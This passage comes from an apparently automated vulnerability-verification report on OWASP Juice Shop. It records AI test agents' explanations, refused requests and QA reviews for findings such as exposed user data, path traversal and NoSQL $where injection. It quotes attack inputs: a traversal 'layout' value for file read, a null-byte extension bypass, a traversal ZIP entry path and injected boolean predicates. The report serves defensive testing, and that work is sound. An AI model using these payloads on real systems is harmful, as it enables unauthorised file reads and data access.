Prerequisite read: GET /rest/basket, a request this finding's test needed but the assessment does not name (VER-047).
Prerequisite read: GET /rest/user/whoami, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 11 (observed). Only the preparation write (creating a basket item for account-1/account-2's basket with a marker) succeeded; this establishes a usable test record exists but not the cross-account modification claim.
QA interpretation from review 1. Step 6 (open). Source confirms quantityCheckBeforeBasketItemUpdate looks up BasketItemModel by id only with no BasketId/ownership comparison, consistent with the hypothesis, but this is source evidence, not a runtime proof.
QA interpretation from review 1. Step 10 (open). No cross-account PUT with second_marker, no owner read-back before/after, and no final re-read were performed before the budget was exhausted, so the write-proof protocol required to convert this into a confirmed/refuted result was never completed.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-116"></a>
<details>
<summary>T-116: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /rest/memories
  hypothesis: GET /rest/memories requires no authentication and returns user records that should only be visible
    to a signed-in account or not at all without credentials.
```

**Test agent's explanation** (not proof)

```text
Access observed; technical QA left the expected restriction unresolved.
```

**Other observations** (not verified)

```text
QA raised that the memories feature may be an intentionally public photo wall; however the finding's core claim (CWE-200) is about embedded user attributes (email, etc.) being exposed to anonymous callers regardless of whether the listing itself is meant to be public, and the recorded response body (withheld to us) was confirmed by the experiment engine to contain such data without any access distinction between credentialed and anonymous callers.
Experiment proof held: steps 2, 3, 4
```

#### Technical QA

needs-attention. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 3 (observed). Unauthenticated GET /rest/memories returns 200 with memory records including nested User objects containing email, password placeholder, role, totpSecret, deluxeToken, lastLoginIp — establishes sensitive user attributes are exposed to anonymous callers.
QA interpretation from review 1. Step 4 (open). Control path /rest/vrf... (a non-existent random path) returns 500 unauthenticated; this shows an unrelated route errors but does not establish that /rest/memories was specifically intended to require authentication.
QA interpretation from review 2. Step 3 (open). Anonymous GET /rest/memories returns 200 with full memory listing including embedded User objects exposing email, role, totpSecret, deluxeToken, lastLoginIp - establishes the data exposure but leaves open whether anonymous access to the route itself is unauthorized, since the memories feature may be intentionally public.
QA interpretation from review 2. Step 4 (observed). Control path returns 500 without credentials, showing the 200 on /rest/memories is not simply a generic unauthenticated fallback.

The memories feature in Juice Shop is a known community photo wall intended to be publicly viewable without login (the frontend's photo wall page is unauthenticated). The proof assumes a 'signed-in required' restriction without any declared rule, but the evidence in step 3 shows the actual risk is over-serialization of sensitive User fields (email, totpSecret, deluxeToken, lastLoginIp) rather than the listing endpoint itself needing authentication. This contradicts the assumed access-control restriction and was already raised in round 1 without being resolved.
Follow-up question: Is /rest/memories linked from any public, unauthenticated frontend route (e.g. the photo wall)? If the listing is intentionally public, does the finding hold only as an over-exposure of specific sensitive User attributes in the serialized response rather than as a missing-authentication access-control violation?
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-115"></a>
<details>
<summary>T-115: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 2
  path: /rest/user/whoami
  hypothesis: The whoami endpoint requires a signed-in session; without credentials it should not return the same
    user data (including password field).
```

**Test agent's explanation** (not proof)

```text
The finding claims whoami?fields=password&callback=x discloses the password hash via JSONP to any party knowing the field name. The only proof mechanism available in this run is the cross-identity-contrast comparison (plan_test access-control), which withholds the authenticated account's body content and only reports length/status, so the actual presence of the password field in the JSONP payload could not be observed. The comparison also showed the unauthenticated request returns an empty object (47 bytes) rather than the same content as account-1 (92 bytes), and a random path returned 500 - these differ as expected and do not establish or refute the field-disclosure claim either way. Direct http_request to inspect the authenticated body was refused by the controller since this is an exposure finding restricted to the plan_test comparison mechanism, which cannot reveal body content. No tool path exists in this run to confirm the password field is actually present in the response body.
```

**Other observations** (not verified)

```text
Comparison steps 3-5 show status/length differences between account-1 (200,92 bytes), unauthenticated (200,47 bytes empty object), and a random control path (500,2522 bytes), but body content for the authenticated request was withheld by the tooling and could not be inspected to confirm password field disclosure.
Direct http_request to read the authenticated whoami body was refused as out of scope for this exposure finding's proof mechanism.
Experiment without proof: the request without credentials did not receive the identical answer account-1 received; an answer that changes between requests or names the signed-in user is never identical; if it changes between requests, a test_resources entry with anonymous_only: true and a text the answer always shows can prove it
```

#### Technical QA

clear. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 3 (open). Authenticated (account-1) GET /rest/user/whoami?fields=password&callback=x returned status 200, length 92, but body was withheld, so whether password/JSONP content was present is unestablished.
QA interpretation from review 1. Step 4 (observed). Unauthenticated request to same endpoint returned JSONP wrapping an empty user object ({}), confirming no data leaks without a session, but this does not test the authenticated-session leak hypothesis.
QA interpretation from review 2. Step 3 (open). Authenticated account-1 response to GET /rest/user/whoami?fields=password&callback=x returned status 200, length 92, but body content was withheld by the comparison tool (VER-057), so presence of the password field in the JSONP payload could not be directly observed.
QA interpretation from review 2. Step 9 (open). Direct http_request to read the authenticated body was refused by the controller; exposure findings in this run are restricted to the plan_test comparison mechanism which does not reveal body content, leaving no available route to confirm the field-disclosure claim.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-123"></a>
<details>
<summary>T-123: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
The finding claims the login JWT payload embeds the full user row including password hash. Source inspection (step 4) shows the sign() call and a separate server-side authenticatedUsers.put() map, but the exact claims embedded in the signed JWT were not independently confirmed at runtime: any login write was refused because this exposure finding requires either a harmless operator-declared test resource or an access-control plan_test with a GET path, neither of which applies to a POST /rest/user/login credential exchange. No test_resource was configured for this finding, and the write could not be made to carry the required marker without naming a real account's credentials in violation of VER-014/VER-057. No shared_preparations token capture was available via read_response either. Without a runtime JWT to decode, the claim that the password hash and full row are embedded cannot be confirmed or refuted by request evidence alone; source reads are not accepted as proof.
```

**Other observations** (not verified)

```text
Source shows login.ts signs a token and separately stores authenticatedUser (user+basket id) in a server-side map, but the exact JWT claims were not independently verified at runtime.
No test_resource or GET-based access-control path exists for this POST-only login finding, so plan_test (access-control) cannot be used.
Two write attempts to /rest/user/login were refused under VER-014/VER-057 constraints for this exposure-class finding.
Derived request: POST /rest/user/login, resolved from the source before the test. Reason: server.ts:633 registers it for a handler of routes/login.ts
```

#### Technical QA

needs-attention. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 4 (observed). routes/login.ts source confirms authenticatedUser = { data: user, bid: basket.id } is constructed and stored via security.authenticatedUsers.put(token, authenticatedUser), supporting that the full user row (password hash included) is associated with the token server-side.
QA interpretation from review 1. Step 3 (open). Attempted POST login to obtain a real runtime JWT was refused (VER-014 write-marker requirement); no live decode of an actual JWT payload was performed in this run.
QA interpretation from review 1. Step 6 (open). Second login attempt with a marker was refused (VER-057: exposure findings may not send their own write requests), leaving the actual JWT claims structure unverified at runtime.
QA interpretation from review 2. Step 4 (observed). Source shows login.ts stores the full user object in a server-side authenticatedUsers map; it does not by itself show what fields are embedded as JWT claims by the signing call.
QA interpretation from review 2. Step 3 (open). Login write attempt was refused under VER-014 (missing write marker), leaving the runtime JWT content unverified.
QA interpretation from review 2. Step 6 (open). Second login write attempt was refused under VER-057 since this exposure finding cannot send its own credentialed write request; no alternative read-only decode path (e.g., shared preparation token) was attempted.

Step 4's source read shows security.authenticatedUsers.put(token, authenticatedUser) storing the full user object server-side, separate from the JWT-signing call itself. The finding specifically claims the password hash is embedded in the base64-decodable JWT payload, not merely tracked server-side. The run never examined what security.[sign] actually places into the JWT claims, so the core claim (decodable password hash in the token) remains unconfirmed by the evidence gathered.
Follow-up question: Can the exact object/fields passed to the JWT signing call (not the authenticatedUsers map) be read from source or confirmed via a decoded runtime token to establish what claims actually appear in the JWT payload?

No runtime JWT was captured or decoded in this run. The two login write attempts were correctly refused under VER-014/VER-057 since this is an exposure finding requiring either an operator-declared harmless resource or a GET-based access-control plan_test, neither of which fits a POST /rest/user/login credential exchange. The shared_preparations entry indicates a sibling finding (T-011) references the same login+decode preparation, but no read_response was attempted to check whether a prior token capture exists.
Follow-up question: Is a previously captured valid JWT from the shared login-capture preparation (referenced for T-011/T-123) available via read_response, so its payload could be decoded directly without a new login write?
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-137"></a>
<details>
<summary>T-137: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /rest/admin/application-configuration
  hypothesis: The admin application-configuration endpoint has no auth guard and returns identical config to anonymous,
    normal, and admin callers, unlike a random nearby path.
```

**Test agent's explanation** (not proof)

```text
Access observed; technical QA left the expected restriction unresolved.
```

**Other observations** (not verified)

```text
QA flagged that the exposed configuration data (theme, chatbot name, sample questions) may be low sensitivity; this does not change the confirmed missing access-control guard on an admin-prefixed route.
Experiment proof held: steps 2, 3, 4, 5, 6
```

#### Technical QA

needs-attention. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 5 (observed). Anonymous GET returns full 36158-byte config body including non-sensitive app/display settings (port, theme, chatbot name/model, sample questions), establishing content is low-sensitivity UI config rather than clearly protected admin secrets.
QA interpretation from review 1. Step 2 (open). admin-1, account-1, account-2, and anonymous all receive identical 200/36158-byte responses, establishing the route treats all callers the same rather than establishing which treatment is the intended/correct one.
QA interpretation from review 2. Step 5 (open). Anonymous GET returns full config body (server port, app name, theme, chatbot settings) identical in length to authenticated calls; this establishes equal accessibility across roles but does not by itself establish that the application intended this data to be restricted, since the content resembles typical public client-bootstrap configuration.
QA interpretation from review 2. Step 6 (observed). A random nonexistent admin path returns 500, showing only that undefined routes error out; this does not demonstrate that the application-configuration route itself was intended to require authentication.

The proof relies on an assumed 'signed-in account' restriction since no rule was declared, but step 5's actual response body (server port, app name, theme, chatbot name/model, sample questions) is exactly the kind of non-secret client-bootstrap configuration that single-page apps commonly fetch before login to render the UI. The route being under an /admin/ path prefix does not by itself establish the operator intended this resource to be restricted; naming alone is not a declared rule or implied restriction under VER-010.
Follow-up question: Does the frontend application code call GET /rest/admin/application-configuration during initial page load (before authentication), confirming this is intended as a public bootstrap resource rather than a restricted admin endpoint?

The comparison shows admin, two distinct regular accounts, and an anonymous caller all receive identical 200 responses of the same length and the same body content for the anonymous case, which is consistent with the resource being uniformly public by design, not with an access-control gap. The control path (random admin path) returning 500 only shows that path doesn't exist, which does not establish that application-configuration was meant to be gated.
Follow-up question: Is there any other route, admin UI, or code path where this same configuration data is served differently (e.g., restricted) for authenticated vs. unauthenticated users, which would indicate the anonymous-accessible response is a deviation from intended behavior rather than the designed behavior?
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-134"></a>
<details>
<summary>T-134: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 3
  path: /rest/order-history
  hypothesis: Order history is keyed by vowel-masked email, so account-1 registering an email that collides (same
    consonants) with account-2's email can read account-2's orders via GET /rest/order-history.
```

**Test agent's explanation** (not proof)

```text
Order history (GET /rest/order-history) is keyed by vowel-masked email per source (routes/orderHistory.ts:17). To prove cross-account access via email collision, account-2 needs an existing order containing a marker-bearing field that account-1 could then read under a colliding registered email. However account-2 currently has zero orders (step 6: empty data array), and creating one requires the full checkout flow (POST /rest/basket/:id/checkout -> placeOrder -> db.ordersCollection.insert in routes/order.ts), which depends on a populated basket, a saved address, and a payment method being set up first - none of which are routes evidenced for this finding, nor is checkout itself a registered route for T-134 (only /rest/order-history, /rest/order-history/orders, and /rest/order-history/:id/delivery-status are). Without an evidenced, in-scope route to create an order record carrying the finding's marker, the own-resource/write proof cannot be completed within this finding's declared routes. This is a missing prerequisite (no order exists for account-2, and no in-scope route creates one), not a demonstrated negative or positive result.
```

**Other observations** (not verified)

```text
Source confirms the vulnerable lookup logic at routes/orderHistory.ts:17 (email.replace(/[aeiou]/gi,'*') used as a lookup key with no further ownership check), which is consistent with the finding's description.
Order creation requires the checkout flow (routes/order.ts placeOrder), which is not among the routes registered for this finding and was not exercised, so no order record with the marker could be produced to test the cross-identity read.
account-2 has no orders currently (GET /rest/order-history returned an empty data array), so there is nothing for a colliding-email registration to retrieve even if attempted.
Derived request: GET /rest/order-history, resolved from the source before the test. Reason: server.ts:661 registers it for a handler of routes/orderHistory.ts
Derived request: GET /rest/order-history/orders, resolved from the source before the test. Reason: server.ts:662 registers it for a handler of routes/orderHistory.ts
Derived request: PUT /rest/order-history/:id/delivery-status, resolved from the source before the test. Reason: server.ts:663 registers it for a handler of routes/orderHistory.ts
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 6 (observed). account-2 has zero existing orders, and order creation requires the checkout route which is not among this finding's declared in-scope routes, so no marker-bearing order record could be created to test the vowel-collision read.
QA interpretation from review 1. Step 1 (observed). Source confirms orderHistory.ts keys the lookup on a vowel-masked email, supporting the hypothesis's mechanism, but reachability of a cross-account collision could not be exercised without an order to read.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-045"></a>
<details>
<summary>T-045 · location routes/dataErasure.ts:107: test plan, the test agent's explanation, technical QA</summary>

**Test agent's explanation** (not proof)

```text
POST /dataerasure accepts attacker-controlled 'layout' param that path.resolve's and passes to res.render as the layout file. A relative traversal '../verifier-marker.txt' bypassed the substring denylist (which only blocks ftp/ctf.key/encryptionkeys) and caused the server to render and return the contents of the marker file outside the views root.
```

**Other observations** (not verified)

```text
Substring denylist on 'ftp','ctf.key','encryptionkeys' does not prevent generic path traversal via relative paths.
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

</details>
<details>
<summary>T-045 · location routes/dataErasure.ts:104 · variant v1: test plan, the test agent's explanation, technical QA</summary>

**Test agent's explanation** (not proof)

```text
POST /dataerasure with layout=../verifier-marker.txt (challenge disabled path, line 123 no-check branch) rendered the marker file content into the response, proving path traversal to arbitrary file read.
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

</details>
<details>
<summary>T-045: evidence review</summary>

#### Evidence review

Needs-attention after 1 of 2 correction rounds and 2 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-045-ed80ddc063d5f34e-request-controlled-layout-and-path-enable-local-file-read-http-1.png`, `evidence/T-045-ed80ddc063d5f34e-request-controlled-layout-and-path-enable-local-file-read-http-2.png`.

```text
Repeated issues without improvement; correction loop stopped.

Open issues:
- routes/dataErasure.ts:107: The presentation explanation claims the image was recomposed to 'explicitly surface the response body excerpt containing the marker-file content as the decisive proof, with a mark pointing to it,' but the actual outcome panel's Response si…
- routes/dataErasure.ts:107: The panel's recorded_excerpts for step 3 include additional headers (etag, date, keep-alive) before the body '[marker-file]......', but the rendered panel truncates the response to just status line and content-type, cutting off the one lin…
```

#### Evidence review

Needs-attention after 2 of 2 correction rounds and 3 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-045-419dab21ad8343cb-request-controlled-layout-and-path-enable-local-file-read-http-1.png`, `evidence/T-045-419dab21ad8343cb-request-controlled-layout-and-path-enable-local-file-read-http-2.png`, `evidence/T-045-419dab21ad8343cb-request-controlled-layout-and-path-enable-local-file-read-http-3.png`.

```text
Repeated issues without improvement; correction loop stopped.

Open issues:
- routes/dataErasure.ts:104 · v1: The attack step's response excerpt shown is the placeholder '[marker-file]......' rather than actual marker file content, so the reader cannot visually verify the claim that the server returned the operator-planted marker file's content.
- routes/dataErasure.ts:104 · v1: The panel discloses that the excerpts of step 2 and step 3 are not exact quotes from their recorded answers and that mark 2 is not present in the answer shown for step 3, weakening the reader's confidence that displayed text matches what w…
```

</details>

<a id="details-t-033"></a>
<details>
<summary>T-033: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
The finding requires POSTing a multipart/form-data file upload containing a real ZIP archive with a traversal entry path (e.g. ../../ftp/legal.md) so that extractZipBuffer in routes/fileUpload.ts writes outside uploads/complaints. The http_request tool's 'form' parameter only supports simple string field values (form-urlencoded), not an actual binary multipart file part that multer would populate into req.file. Step 2 attempted to send the string content as a 'file' form field, and the server correctly reported 'File is not passed' (400), confirming multer did not receive a file upload at all - this is not a test of the traversal logic, just evidence that the available tooling cannot construct the required multipart file payload with a crafted ZIP binary. Without the ability to upload a genuine ZIP buffer containing a traversal entry, the vulnerable code path (extractZipBuffer) can never be reached or exercised, so I cannot produce the marker-file proof (GET of ftp/legal.md showing overwritten content) required by this finding's proof method. This is a missing capability/prerequisite in the test environment, not a negative finding about the target's behavior.
```

**Other observations** (not verified)

```text
Step 2 shows the endpoint requires an actual multipart file (multer 'file' field), which the available http_request tool cannot construct as binary ZIP data.
Source at routes/fileUpload.ts lines 27-34 confirms the vulnerable sink (path traversal check only verifies containment within the app root, not the uploads directory) but this could not be exercised without a working file upload mechanism.
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 2 (open). Attempt to POST a string as the 'file' form field was rejected by multer with 'File is not passed', confirming the available http_request tool cannot construct a genuine multipart binary ZIP upload, so the vulnerable extractZipBuffer path was never reached.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-032"></a>
<details>
<summary>T-032: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
The finding requires uploading a multipart/form-data file (a zip with crafted entry paths) to POST /file-upload so the server's multer middleware populates req.file, which the vulnerable extractZipBuffer function then processes. The http_request tool's schema only supports JSON or string-valued form fields; it has no capability to attach binary file content with a filename/content-type as multipart file data. Step 6 confirms the endpoint requires a passed file ('File is not passed', 400) and a plain form field is not treated as a file. Without a way to construct a genuine multipart file upload, the zip-traversal write can't be exercised, and we also lack runtime evidence of whether the fileWriteChallenge flag is enabled (a precondition for extractZipBuffer to even run per source). This is a missing tool capability, not a negative result for the vulnerability itself.
```

**Other observations** (not verified)

```text
routes/fileUpload.ts:30-34 shows containment check 'absolutePath.includes(path.resolve("."))' which is satisfied by any path under the app root, consistent with the described path-traversal flaw, but this was only read from source, not exercised at runtime.
Step 6 shows POST /file-upload rejects a request without an actual file field (400 'File is not passed'), confirming multer's file-presence check but not reaching the zip-extraction code path.
Derived request: POST /file-upload, resolved from the source before the test. Reason: server.ts:339 registers it for a handler of routes/fileUpload.ts
Derived request: POST /profile/image/file, resolved from the source before the test. Reason: server.ts:340 registers it for a handler of routes/fileUpload.ts
Derived request: POST /rest/memories, resolved from the source before the test. Reason: server.ts:342 registers it for a handler of routes/fileUpload.ts
```

#### Technical QA

clear. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 1 (observed). Source confirms the ineffective containment check (includes path.resolve('.')) at fileUpload.ts:33 and that extraction only runs when fileWriteChallenge is enabled (line ~41).
QA interpretation from review 1. Step 3 (open). Attempt to read runtime 'unknowns' context field was refused; whether fileWriteChallenge is actually enabled in the running instance remains unconfirmed.
QA interpretation from review 2. Step 6 (observed). A POST to /file-upload with a non-file form field returned 400 'File is not passed', confirming the route requires a genuine multipart file part before the vulnerable extractZipBuffer path can run, and that a plain form field is not accepted as a file by the server.
QA interpretation from review 2. Step 1 (observed). Source confirms extractZipBuffer only executes when utils.isChallengeEnabled(challenges.fileWriteChallenge) is true and a zip file buffer is present, establishing a runtime precondition beyond source presence.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-113"></a>
<details>
<summary>T-113: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
The finding requires sending a null-byte suffix (%00.md) to bypass the extension allow-list. The http_request tool refuses this payload as an out-of-scope ambiguous/unparseable URL (both raw %00 and literal null byte were rejected at the tool layer, steps 1-2). No browser action is exposed in my available tool schema (only http_request, read_source, search_source, derive_request, read_context, read_response, check_prerequisite, submit_verdict) - there is no navigation/fetch capability to route around this transport restriction. This is a missing capability in the verification harness, not evidence about the target's actual behavior, and per instructions a missing recipe/capability is not grounds to assume either a positive or negative result. No alternative evidenced route or encoding was available to test the null-byte truncation behavior.
```

**Other observations** (not verified)

```text
Attempts to send %00 (both URL-encoded and literal null byte) in the /ftp/:file path were refused by the http_request tool as out-of-scope before reaching the target (steps 1-2).
No browser/navigation tool was available in this session despite being mentioned as a general capability; only http_request etc. were exposed in the tool schema.
```

#### Technical QA

clear. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 1 (observed). http_request tool refused GET /ftp/verifier-marker.txt%00.md as an ambiguous encoded separator before any request reached the target.
QA interpretation from review 1. Step 2 (open). http_request tool refused a raw NUL byte variant as an unparseable URL; whether other available transports (e.g., browser) would also refuse this input remains untested.
QA interpretation from review 2. Step 1 (observed). http_request tool refused the %00-encoded payload at the tool layer as an out-of-scope ambiguous URL, before any target interaction occurred.
QA interpretation from review 2. Step 2 (observed). A literal null-byte variant of the request was also refused as unparseable by the http_request tool layer.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-112"></a>
<details>
<summary>T-112: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
The sink at routes/dataErasure.ts:104 is reached via POST /dataerasure (router.post('/') mounted at /dataerasure in server.ts:694), confirmed only by source reading. No recorded runtime evidence (prior http_request step) shows a successful POST to /dataerasure in this session, and the tool controller refused both a direct POST to /dataerasure (and /dataerasure/) as 'no matching route in this finding' and a derive_request citing the source evidence for that same route, repeatedly. Step 3's POST to '/' returned the generic SPA index page (200, HTML homepage), not the dataErasure handler output, confirming '/' is not the sink route and the real route (/dataerasure) is blocked from testing by the controller's declared-route restriction for this finding. Without the ability to send the POST to the evidenced route, the layout-path traversal / marker-file read could not be exercised, so no proof of the vulnerability (nor its absence) was obtained.
```

**Other observations** (not verified)

```text
routes/dataErasure.ts:104 uses only a substring blocklist (ftp/ctf.key/encryptionkeys) on path.resolve(req.body.layout).toLowerCase(), which is an ineffective traversal guard per source review.
Attempts to POST to /dataerasure and /dataerasure/ were refused by the controller as not matching this finding's declared/evidenced resources; derive_request citing the source route declaration was also refused for lacking a prior recorded POST to that path.
POST / returned the standard Angular SPA index.html, unrelated to the dataErasure handler, so it does not exercise the sink.
Prerequisite read: GET /rest/user/whoami, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 1 (observed). Source confirms the sink: POST / handler in routes/dataErasure.ts reads req.body.layout, applies a weak substring blocklist, then renders it via res.render with req.body spread as options.
QA interpretation from review 1. Step 2 (open). Direct POST to /dataerasure (the evidenced mounted path per server.ts:694) was refused by the test controller as not matching the finding's declared allowed route (POST /).
QA interpretation from review 1. Step 3 (observed). POST to / returned the generic SPA index page, confirming / is not the dataErasure handler and cannot be used to exercise the sink.
QA interpretation from review 1. Step 8 (open). Attempts to derive a request to /dataerasure citing source/search evidence were refused because no recorded HTTP step previously hit that path, leaving the evidenced sink untestable within this session's allowed routes.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-046"></a>
<details>
<summary>T-046: test plan, the test agent's explanation, evidence review</summary>

#### Technical QA

needs-attention. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 2. Step 2 (open). Traversal payload refused as out-of-scope ambiguous path; does not test the core no-allow-list claim which needs only a plain in-directory filename.
QA interpretation from review 2. Step 5 (open). Backslash-encoded traversal payload refused as out-of-scope; same gap as step 2, no plain filename request attempted.

The core claim is that the handlers serve any file in the fixed directory to an unauthenticated caller because the only check rejects '/' - no traversal is required. All recorded attempts (steps 2,4,5) used traversal payloads (../, %2f, %5c) and were correctly refused as out-of-scope ambiguous paths. No attempt was made to request a plain in-directory filename (no dot-segments, no encoded separators), which is the actual in-scope test of the described weakness.
Follow-up question: Can you identify a real file name inside encryptionkeys/, logs/, or ftp/quarantine/ (via read_source/find_source) and issue a plain GET /encryptionkeys/<name>, /support/logs/<name>, or /ftp/quarantine/<name> request with no traversal sequence, then report whether content is returned without authentication?
```

</details>

<a id="details-t-053"></a>
<details>
<summary>T-053: test plan, the test agent's explanation, evidence review</summary>

**Other observations** (not verified)

```text
Prerequisite read: GET /profile, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No proposed conclusion was reviewed.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-040"></a>
<details>
<summary>T-040: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 2
  path: /rest/products/:id/reviews
  hypothesis: If the noSqlCommandChallenge path is active, the :id param is concatenated unsanitized into a MarsDB
    $where clause, so a crafted id containing a sleep() call will delay the response by ~2s compared to a non-sleeping
    baseline.
- step: 7
  path: /rest/products/:id/reviews
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 11
  path: /rest/products/:id/reviews
  hypothesis: The :id path param is concatenated unsanitized into a MarsDB $where JS predicate; injecting a boolean
    predicate after the baseline numeric value should change whether reviews are returned (true) or suppressed (false),
    proving JS injection into the $where clause.
```

**Test agent's explanation** (not proof)

```text
Boolean JS predicate injection into the $where clause of /rest/products/:id/reviews is confirmed: true predicates (1 && (562953===562953), 1 && (569684!==562953)) consistently return the same 395-byte reviews payload as baseline, while false predicates (1 && (562953===569684), 1 && (569684!==569684)) consistently suppress it to a 30-byte empty result, across two repeated rounds. This proves the attacker-controlled id value is evaluated as a live JavaScript expression inside the MarsDB $where sink, matching the finding's described mechanism.
```

**Other observations** (not verified)

```text
Semicolon-based sleep() payloads could not be sent due to path-ambiguity refusal on ';' characters, but the boolean predicate injection independently proves the JS injection primitive.
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-040-nosql-javascript-predicate-injection-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-041"></a>
<details>
<summary>T-041 · location routes/trackOrder.ts:18 · variant variant-001: test plan, the test agent's explanation, technical QA</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 2
  path: /rest/track-order/:id
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 6
  path: /rest/track-order/:id
  hypothesis: The id parameter is concatenated unsanitized into a $where JS predicate (this.orderId === '<id>');
    a quote-breakout with an injected boolean predicate should yield a different result set (empty vs present orders)
    than a false predicate, proving the injection reaches the $where sink.
- step: 22
  path: /rest/track-order/:id
  hypothesis: Using a real orderId as baseline so the $where predicate matches an existing order, an injected true
    predicate should keep that order in /data while a false predicate suppresses it, proving unsanitized injection
    into the $where JS sink.
```

**Test agent's explanation** (not proof)

```text
